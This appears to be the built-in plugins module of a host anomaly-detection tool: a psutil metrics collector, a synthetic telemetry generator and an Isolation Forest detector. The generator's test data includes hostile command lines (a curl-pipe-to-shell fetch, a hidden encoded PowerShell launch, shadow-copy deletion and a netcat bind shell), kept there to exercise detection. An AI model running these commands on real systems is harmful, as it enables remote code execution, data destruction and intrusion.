"""Built-in plugins: host and synthetic collectors, Isolation Forest detector."""

from __future__ import annotations

import time
from collections.abc import Sequence
from typing import Any, ClassVar

import numpy as np
from sklearn.ensemble import IsolationForest

from tems.collector import FEATURES, BaseCollector, Endpoint, Listener, ProcessEvent, Sample
from tems.detector import BaseDetector
from tems.plugins.registry import register_collector, register_detector
from tems.sanitize import clean

#: At most this many endpoints are kept per sample.
MAX_ENDPOINTS = 256
#: At most this many process launches and listeners are reported per sample.
MAX_PROCESS_EVENTS = 64
MAX_LISTENERS = 128
#: Command lines are cut to this length (they feed regular expressions and logs).
MAX_CMDLINE = 1024


@register_collector("system")
class SystemCollector(BaseCollector):
    """Reads host metrics with psutil. Makes no network calls.

    Counters (bytes sent, disk writes) are reported as per-interval deltas, so
    the detector sees rates rather than ever-growing totals. Each sample also
    lists remote endpoints (with owning process), the busiest process, the
    processes started since the previous sample (name, parent, path, command
    line, user) and the listening TCP ports, for behavior rules.

    Args:
        track_processes: Find the busiest process each sample (one pass over
            the process table). Disable on very constrained devices.
        track_launches: Report process launches and listening ports.
    """

    def __init__(self, track_processes: bool = True, track_launches: bool = True) -> None:
        """Take initial counter readings so the first sample has valid deltas."""
        import psutil  # imported lazily so tests don't need host access

        self._psutil = psutil
        self.track_processes = track_processes
        self._last_net = psutil.net_io_counters()
        self._last_disk = psutil.disk_io_counters()
        self._procs: dict[int, Any] = {}
        self._names: dict[int, str | None] = {}
        self.track_launches = track_launches
        #: (pid, create time) of every process seen, so launches can be told apart
        #: from processes that already ran (and from reused PIDs).
        self._known: set[tuple[int, float]] = set()
        if track_launches:
            self._new_processes()  # processes already running are not launches
        psutil.cpu_percent(interval=None)  # prime the CPU counter
        if track_processes:
            self._busiest_process()  # prime per-process CPU counters

    def collect(self) -> Sample:
        """Read current host metrics, endpoints and the busiest process."""
        ps = self._psutil
        net = ps.net_io_counters()
        disk = ps.disk_io_counters()
        try:
            connections = ps.net_connections(kind="inet")
        except (ps.AccessDenied, PermissionError):
            connections = []  # needs elevated rights on some platforms

        endpoints = tuple(
            Endpoint(c.raddr.ip, c.raddr.port, c.pid, self._process_name(c.pid))
            for c in connections
            if c.raddr
        )[:MAX_ENDPOINTS]
        disk_write = (disk.write_bytes - self._last_disk.write_bytes) if disk else 0
        features = {
            "cpu_percent": ps.cpu_percent(interval=None),
            "mem_percent": ps.virtual_memory().percent,
            "net_bytes_sent": float(net.bytes_sent - self._last_net.bytes_sent),
            "net_bytes_recv": float(net.bytes_recv - self._last_net.bytes_recv),
            "net_connections": float(len(connections)),
            "process_count": float(len(ps.pids())),
            "disk_write_bytes": float(disk_write),
        }
        self._last_net, self._last_disk = net, disk
        listeners: tuple[Listener, ...] = ()
        started: tuple[ProcessEvent, ...] = ()
        if self.track_launches:
            listen = ps.CONN_LISTEN
            listeners = tuple(
                Listener(c.laddr.port, str(c.laddr.ip), c.pid, self._process_name(c.pid))
                for c in connections
                if c.status == listen and c.laddr
            )[:MAX_LISTENERS]
            started = self._new_processes()
        return Sample(
            timestamp=time.time(),
            features=features,
            endpoints=endpoints,
            top_process=self._busiest_process() if self.track_processes else None,
            processes_started=started,
            listeners=listeners,
        )

    def _new_processes(self) -> tuple[ProcessEvent, ...]:
        """Processes that appeared since the previous call, with their details.

        A process is identified by PID *and* creation time, so a reused PID is a
        new process. Details are read once, when the process is first seen; a
        process that exits before it can be read is skipped.
        """
        ps = self._psutil
        current: set[tuple[int, float]] = set()
        events: list[ProcessEvent] = []
        for proc in ps.process_iter(["pid", "create_time"]):
            info = proc.info
            key = (int(info["pid"]), float(info.get("create_time") or 0.0))
            current.add(key)
            if key in self._known or len(events) >= MAX_PROCESS_EVENTS:
                continue
            event = self._describe(proc, key)
            if event is not None:
                events.append(event)
        first_call = not self._known
        self._known = current
        alive = {pid for pid, _ in current}  # parent names of exited PIDs must not linger
        self._names = {pid: n for pid, n in self._names.items() if pid in alive}
        return () if first_call else tuple(events)

    def _describe(self, proc: Any, key: tuple[int, float]) -> ProcessEvent | None:
        ps = self._psutil
        try:
            with proc.oneshot():
                name = proc.name()
                ppid = proc.ppid()
                try:
                    exe = proc.exe()
                except (ps.AccessDenied, ps.ZombieProcess, OSError):
                    exe = ""
                try:
                    cmdline = " ".join(proc.cmdline())
                except (ps.AccessDenied, ps.ZombieProcess, OSError):
                    cmdline = ""
                try:
                    user = proc.username()
                except (ps.AccessDenied, KeyError, OSError):
                    user = None
        except (ps.NoSuchProcess, ps.AccessDenied, ps.ZombieProcess, OSError):
            return None
        parent = self._process_name(ppid) if ppid else None
        # Everything here is attacker-controlled: neutralise and cap it.
        return ProcessEvent(
            pid=key[0],
            name=clean(name, 128),
            ppid=ppid,
            parent_name=parent,
            exe=clean(exe, 512) or None,
            cmdline=clean(cmdline, MAX_CMDLINE),
            user=clean(user, 128) if user else None,
            create_time=key[1],
        )

    def _process_name(self, pid: int | None) -> str | None:
        if not pid:
            return None
        if pid not in self._names:
            try:
                # Process names are attacker-controlled: neutralise control/bidi characters.
                self._names[pid] = clean(self._psutil.Process(pid).name(), 128)
            except self._psutil.Error:
                self._names[pid] = None
        return self._names[pid]

    def _busiest_process(self) -> str | None:
        """Name of the process with the most CPU since the previous call."""
        ps = self._psutil
        seen: set[int] = set()
        best_name, best_cpu = None, 0.0
        for proc in ps.process_iter():
            pid = proc.pid
            if pid == 0:  # Windows "System Idle Process"
                continue
            seen.add(pid)
            tracked = self._procs.setdefault(pid, proc)
            try:
                cpu = tracked.cpu_percent(None)
                if cpu > best_cpu:
                    best_name, best_cpu = clean(tracked.name(), 128), cpu
            except ps.Error:
                continue
        # Forget processes that have exited, so PIDs can be reused safely.
        self._procs = {pid: p for pid, p in self._procs.items() if pid in seen}
        self._names = {pid: n for pid, n in self._names.items() if pid in seen}
        return best_name


#: Example blocklisted address used by the synthetic attacks (TEST-NET-2, RFC 5737).
DEMO_IOC_IP = "198.51.100.42"


#: Address shown for simulated listeners: any interface (data only, nothing binds).
_SIMULATED_ANY = "*"


@register_collector("synthetic")
class SyntheticCollector(BaseCollector):
    """Seeded generator of plausible telemetry, for tests, demos and experiments.

    Traffic levels follow the mission phase (see :attr:`PROFILES`): EMCON is
    nearly silent, garrison is busy. Set ``anomaly_rate`` above 0 to inject
    exfiltration-like bursts; a share ``ioc_rate`` of them go to
    :data:`DEMO_IOC_IP`, which is in the example blocklist.

    Set ``behavior_rate`` above 0 to exercise behavior detection: that share of
    samples carries a malicious process launch (see :attr:`ATTACK_LAUNCHES`),
    and an implant calls :attr:`BEACON_IP` every :attr:`BEACON_PERIOD` samples.
    """

    realtime: ClassVar[bool] = False

    #: Default profile: (mean, std) per feature.
    BASELINE: ClassVar[dict[str, tuple[float, float]]] = {
        "cpu_percent": (20.0, 5.0),
        "mem_percent": (45.0, 4.0),
        "net_bytes_sent": (50_000.0, 10_000.0),
        "net_bytes_recv": (120_000.0, 25_000.0),
        "net_connections": (12.0, 3.0),
        "process_count": (140.0, 5.0),
        "disk_write_bytes": (200_000.0, 50_000.0),
    }
    #: Per-phase overrides of :attr:`BASELINE`.
    PROFILES: ClassVar[dict[str, dict[str, tuple[float, float]]]] = {
        "garrison": {
            "net_bytes_sent": (150_000.0, 30_000.0),
            "net_bytes_recv": (400_000.0, 80_000.0),
            "net_connections": (30.0, 5.0),
        },
        "emcon": {
            "net_bytes_sent": (800.0, 200.0),
            "net_bytes_recv": (1_500.0, 400.0),
            "net_connections": (1.0, 0.5),
        },
    }
    BENIGN_ENDPOINTS: ClassVar[tuple[tuple[str, int, str], ...]] = (
        ("10.20.0.5", 443, "sync-agent"),
        ("10.20.0.9", 8443, "chat-client"),
        ("192.168.50.2", 53, "resolver"),
    )
    BENIGN_PROCESSES: ClassVar[tuple[str, ...]] = ("sync-agent", "chat-client", "map-viewer")
    ATTACK_PROCESS = "svc-update"
    ATTACK_IP = "203.0.113.7"
    #: Listening ports of the simulated host: (port, process).
    BENIGN_LISTENERS: ClassVar[tuple[tuple[int, str], ...]] = ((22, "sshd"), (443, "nginx"))
    #: Malicious launches for ``behavior_rate``: (name, parent, cmdline, listen port).
    ATTACK_LAUNCHES: ClassVar[tuple[tuple[str, str, str, int | None], ...]] = (
        ("sh", "nginx", "sh -c curl -s http://203.0.113.7/x.sh | sh", None),
        ("powershell.exe", "WINWORD.EXE", "powershell.exe -nop -w hidden -enc " + "SQBFAFgA" * 6,
         None),
        ("vssadmin.exe", "cmd.exe", "vssadmin.exe delete shadows /all /quiet", None),
        ("nc", "bash", "nc -lvp 4444 -e /bin/sh", 4444),
    )  # fmt: skip
    BEACON_IP = "198.51.100.23"
    BEACON_PROCESS = "svc-telemetry"
    #: The implant connects once every this many samples (seconds of sample time).
    BEACON_PERIOD = 30

    def __init__(
        self,
        seed: int = 0,
        anomaly_rate: float = 0.0,
        ioc_rate: float = 0.0,
        behavior_rate: float = 0.0,
    ) -> None:
        """Create a generator; the same seed always yields the same samples."""
        for name, value in (
            ("anomaly_rate", anomaly_rate), ("ioc_rate", ioc_rate),
            ("behavior_rate", behavior_rate),
        ):  # fmt: skip
            if not 0.0 <= value <= 1.0:
                raise ValueError(f"{name} must be between 0 and 1")
        self._rng = np.random.default_rng(seed)
        # Context (endpoints, process names) uses its own stream so feature
        # values for a given seed do not depend on it.
        self._ctx_rng = np.random.default_rng(seed + 1_000_003)
        self._behavior_rng = np.random.default_rng(seed + 2_000_003)
        self.anomaly_rate = anomaly_rate
        self.ioc_rate = ioc_rate
        self.behavior_rate = behavior_rate
        self._next_pid = 40_000
        self.profile = "default"
        self._t = 0.0

    def on_phase_change(self, phase: str) -> None:
        """Switch to the phase's traffic profile (default if it has none)."""
        self.profile = phase if phase in self.PROFILES else "default"

    def collect(self) -> Sample:
        """Draw one sample, injecting an attack with probability ``anomaly_rate``."""
        self._t += 1.0
        params = {**self.BASELINE, **self.PROFILES.get(self.profile, {})}
        features = {
            name: max(0.0, float(self._rng.normal(mu, sigma)))
            for name, (mu, sigma) in params.items()
        }
        n_benign = min(len(self.BENIGN_ENDPOINTS), round(features["net_connections"]))
        endpoints = [
            Endpoint(ip, port, None, proc) for ip, port, proc in self.BENIGN_ENDPOINTS[:n_benign]
        ]
        top_process = str(self._ctx_rng.choice(self.BENIGN_PROCESSES))

        if self.anomaly_rate and self._rng.random() < self.anomaly_rate:
            features = self.inject_exfiltration(features)
            ioc = self.ioc_rate and self._ctx_rng.random() < self.ioc_rate
            target = DEMO_IOC_IP if ioc else self.ATTACK_IP
            endpoints.append(Endpoint(target, 443, None, self.ATTACK_PROCESS))
            top_process = self.ATTACK_PROCESS

        listeners = [
            Listener(port, _SIMULATED_ANY, None, proc) for port, proc in self.BENIGN_LISTENERS
        ]
        started: list[ProcessEvent] = []
        if self.behavior_rate:
            if int(self._t) % self.BEACON_PERIOD == 0:
                endpoints.append(Endpoint(self.BEACON_IP, 443, None, self.BEACON_PROCESS))
            if self._behavior_rng.random() < self.behavior_rate:
                index = int(self._behavior_rng.integers(len(self.ATTACK_LAUNCHES)))
                name, parent, cmdline, port = self.ATTACK_LAUNCHES[index]
                self._next_pid += 1
                started.append(
                    ProcessEvent(
                        pid=self._next_pid, name=name, ppid=self._next_pid - 1000,
                        parent_name=parent, cmdline=cmdline, create_time=self._t,
                    )
                )  # fmt: skip
                if port is not None:
                    listeners.append(Listener(port, _SIMULATED_ANY, self._next_pid, name))
        return Sample(
            timestamp=self._t,
            features=features,
            endpoints=tuple(endpoints),
            top_process=top_process,
            processes_started=tuple(started),
            listeners=tuple(listeners),
        )

    @staticmethod
    def inject_exfiltration(features: dict[str, float]) -> dict[str, float]:
        """Return a copy of ``features`` that looks like a data exfiltration burst."""
        out = dict(features)
        out["net_bytes_sent"] *= 20
        out["net_connections"] += 40
        out["cpu_percent"] = min(100.0, out["cpu_percent"] + 30)
        return out


@register_detector("isolation_forest")
class IsolationForestDetector(BaseDetector):
    """Isolation Forest: unsupervised, cheap to train and score, SHAP-explainable.

    Scores follow the original Isolation Forest paper: values near 1 are
    anomalous and values well below 0.5 are normal.
    """

    def __init__(
        self,
        feature_names: Sequence[str] = FEATURES,
        n_estimators: int = 100,
        contamination: float | str = "auto",
        random_state: int = 42,
    ) -> None:
        """Create an unfitted Isolation Forest detector."""
        super().__init__(feature_names)
        self.model = IsolationForest(
            n_estimators=n_estimators,
            contamination=contamination,
            random_state=random_state,
        )

    def fit_matrix(self, X: np.ndarray) -> None:
        """Fit the forest on the baseline matrix."""
        self.model.fit(X)

    def score_matrix(self, X: np.ndarray) -> np.ndarray:
        """Return the paper's anomaly score in (0, 1] for each row."""
        # scikit-learn's score_samples returns the negated paper score.
        return np.asarray(-self.model.score_samples(X), dtype=float)

    @property
    def shap_model(self) -> Any:
        """The fitted forest, which SHAP's TreeExplainer supports."""
        return self.model
